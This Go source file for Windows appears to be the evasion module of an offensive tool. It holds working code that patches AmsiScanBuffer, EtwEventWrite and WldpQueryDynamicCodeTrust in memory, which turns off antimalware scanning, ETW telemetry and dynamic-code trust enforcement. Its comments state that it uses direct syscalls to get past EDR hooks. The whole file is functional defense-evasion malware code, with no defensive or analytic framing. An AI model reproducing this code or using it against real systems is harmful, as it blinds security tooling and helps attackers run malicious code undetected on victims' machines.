//go:build windows

// Package evasion provides AMSI/ETW/WLDP patching, anti-debug checks,
// and ntdll unhooking via \KnownDlls. All sensitive operations go through
// direct syscalls (via winsys.DoSyscall) to bypass EDR userland hooks.
package evasion

import (
	"go-run/internal/winsys"
	"syscall"
	"unsafe"
)

var (
	modKernel32      = syscall.NewLazyDLL("kernel32.dll")
	modNtdll         = syscall.NewLazyDLL("ntdll.dll")
	procGetModHandle = modKernel32.NewProc("GetModuleHandleW")
	procGetProcAddr  = modKernel32.NewProc("GetProcAddress")
	procLoadLibraryA = modKernel32.NewProc("LoadLibraryA")
)

// PatchAll patches AMSI, ETW, and WLDP in the current process.
//
//   AmsiScanBuffer        → xor eax,eax; ret   (always returns AMSI_RESULT_CLEAN=0)
//   EtwEventWrite         → ret                (silences ETW telemetry)
//   WldpQueryDynamicCodeTrust → xor eax,eax; ret (returns S_OK=0, disables WDAC enforcement)
//
// Memory permissions are changed via NtProtectVirtualMemory (direct syscall) so
// the VirtualProtect call itself never passes through any EDR hook.
func PatchAll() {
	patchAMSI()
	patchETW()
	patchWLDP()
}

func patchAMSI() {
	amsiName, _ := syscall.BytePtrFromString("amsi.dll")
	amsiBase, _, _ := procLoadLibraryA.Call(uintptr(unsafe.Pointer(amsiName)))
	if amsiBase == 0 {
		return
	}
	fnName, _ := syscall.BytePtrFromString("AmsiScanBuffer")
	addr, _, _ := procGetProcAddr.Call(amsiBase, uintptr(unsafe.Pointer(fnName)))
	if addr == 0 {
		return
	}
	// xor eax,eax; ret — always returns 0 (AMSI_RESULT_CLEAN)
	patch(addr, []byte{0x31, 0xC0, 0xC3})
}

func patchETW() {
	ntdllW, _ := syscall.UTF16PtrFromString("ntdll.dll")
	ntdllBase, _, _ := procGetModHandle.Call(uintptr(unsafe.Pointer(ntdllW)))
	if ntdllBase == 0 {
		return
	}
	fnName, _ := syscall.BytePtrFromString("EtwEventWrite")
	addr, _, _ := procGetProcAddr.Call(ntdllBase, uintptr(unsafe.Pointer(fnName)))
	if addr == 0 {
		return
	}
	// ret — immediate return, no event written
	patch(addr, []byte{0xC3})
}

func patchWLDP() {
	wldpName, _ := syscall.BytePtrFromString("wldp.dll")
	wldpBase, _, _ := procLoadLibraryA.Call(uintptr(unsafe.Pointer(wldpName)))
	if wldpBase == 0 {
		return
	}
	fnName, _ := syscall.BytePtrFromString("WldpQueryDynamicCodeTrust")
	addr, _, _ := procGetProcAddr.Call(wldpBase, uintptr(unsafe.Pointer(fnName)))
	if addr == 0 {
		return
	}
	// xor eax,eax; ret — returns S_OK (0), disabling dynamic code trust enforcement
	patch(addr, []byte{0x31, 0xC0, 0xC3})
}

// patch writes bytes at addr using NtProtectVirtualMemory (direct syscall)
// to avoid VirtualProtect hooks. Temporarily marks the page RW, writes,
// then restores the original protection.
func patch(addr uintptr, b []byte) {
	sz := uintptr(len(b))
	base := addr
	var old uint32

	// Change to PAGE_EXECUTE_READWRITE (0x40)
	st := winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
		^uintptr(0), uintptr(unsafe.Pointer(&base)), uintptr(unsafe.Pointer(&sz)),
		0x40, uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)
	if st != 0 {
		return
	}
	for i, v := range b {
		*(*byte)(unsafe.Pointer(addr + uintptr(i))) = v
	}
	// Restore original protection
	winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
		^uintptr(0), uintptr(unsafe.Pointer(&base)), uintptr(unsafe.Pointer(&sz)),
		uintptr(old), uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)
}
